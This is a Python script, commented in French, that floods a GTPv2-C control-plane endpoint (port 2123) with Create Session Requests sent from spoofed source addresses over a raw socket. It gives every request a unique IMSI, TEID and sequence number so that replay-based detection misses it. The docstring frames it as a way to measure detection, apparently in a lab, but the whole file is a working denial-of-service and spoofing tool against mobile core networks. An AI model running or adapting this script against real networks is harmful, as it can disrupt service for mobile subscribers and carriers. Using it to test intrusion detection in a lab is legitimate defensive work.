#!/usr/bin/env python3
"""Attaque distribuee a IDENTIFIANTS UNIQUES (verif 2). Root requis. Mesure la
   detection hors du mecanisme de rejeu : chaque CSR a IMSI/TEID/seq distincts."""
import os, socket, sys, time
try:
    from scapy.all import IP, UDP, conf
    from scapy.contrib.gtp_v2 import GTPHeader
except Exception as e:
    sys.exit("Scapy requis : %s" % e)

CIBLE = os.getenv("CIBLE", "172.22.0.5"); PORT = 2123
SOURCES = max(1, min(254, int(os.getenv("SOURCES", "20"))))
DEBIT = int(os.getenv("DEBIT", "100")); DUREE = float(os.getenv("DUREE", "0"))
IMSI_BASE = int(os.getenv("IMSI_BASE", "1000000")); BASE = os.getenv("BASE", "203.0.113")

TEMPLATE = bytes.fromhex("0100080000010121436587f04b000800534309608937133556000d001800f110000100f11000019b015300030000f11052000100064d000a0000100000000002000000570009008a000000adac160009570009018700000000ac1600074700090008696e7465726e6574800001000063000100014f00050001000000007f0001000048000800000f4240000f42405d001f0049000100055000160061090000000000000000000000000000000000000000720002000000")
IMSI_OFF = 4; TEID_OFF = 72

def tbcd(imsi):
    s = imsi if len(imsi) % 2 == 0 else imsi + "f"
    o = bytearray()
    for i in range(0, len(s), 2):
        a, b = s[i], s[i + 1]
        o.append((0xf0 | int(a, 16)) if b == "f" else ((int(b, 16) << 4) | int(a, 16)))
    return bytes(o)

def corps(imsi, teid):
    body = bytearray(TEMPLATE)
    body[IMSI_OFF:IMSI_OFF + 8] = tbcd(imsi)
    body[TEID_OFF:TEID_OFF + 4] = teid.to_bytes(4, "big")
    return bytes(body)

def main():
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        sys.exit("Lance avec sudo -> sudo python3 attaque_identifiants_uniques.py")
    conf.verb = 0
    raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    raw.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    print("Attaque IDENTIFIANTS UNIQUES -> %s:%d" % (CIBLE, PORT), flush=True)
    print("  sources usurpees : %d  (%s.1 ... %s.%d)" % (SOURCES, BASE, BASE, SOURCES), flush=True)
    print("  debit vise       : %d CSR/s | IMSI a partir de 0010100%08d" % (DEBIT, IMSI_BASE), flush=True)
    print("  -> chaque CSR a IMSI/TEID/seq uniques (pas de rejeu).\n", flush=True)
    tic = 0.02; par_salve = max(1, round(DEBIT * tic))
    n = 0; envoyes = 0; t0 = time.time(); t_aff = t0
    try:
        while DUREE == 0 or (time.time() - t0) < DUREE:
            d0 = time.time()
            for _ in range(par_salve):
                src = "%s.%d" % (BASE, (n % SOURCES) + 1)
                imsi = "0010100%08d" % (IMSI_BASE + n)
                teid = (0x300000 + n) & 0xFFFFFFFF
                seq = (n + 1) & 0xFFFFFF
                gtp = bytes(GTPHeader(gtp_type=32, teid=0, seq=seq) / corps(imsi, teid))
                pkt = bytes(IP(src=src, dst=CIBLE) / UDP(sport=PORT, dport=PORT) / gtp)
                try:
                    raw.sendto(pkt, (CIBLE, 0)); envoyes += 1
                except OSError:
                    pass
                n += 1
            now = time.time()
            if now - t_aff >= 2:
                print("[attaque-unique] %d CSR envoyes | ~%d CSR/s | IMSI uniques : %d"
                      % (envoyes, round(envoyes / (now - t0)), n), flush=True)
                t_aff = now
            dt = time.time() - d0
            if dt < tic: time.sleep(tic - dt)
    except KeyboardInterrupt:
        pass
    raw.close(); duree = max(0.1, time.time() - t0)
    print("\nTermine : %d CSR en %ds (~%d CSR/s), %d IMSI uniques."
          % (envoyes, duree, round(envoyes / duree), n), flush=True)

if __name__ == "__main__":
    main()
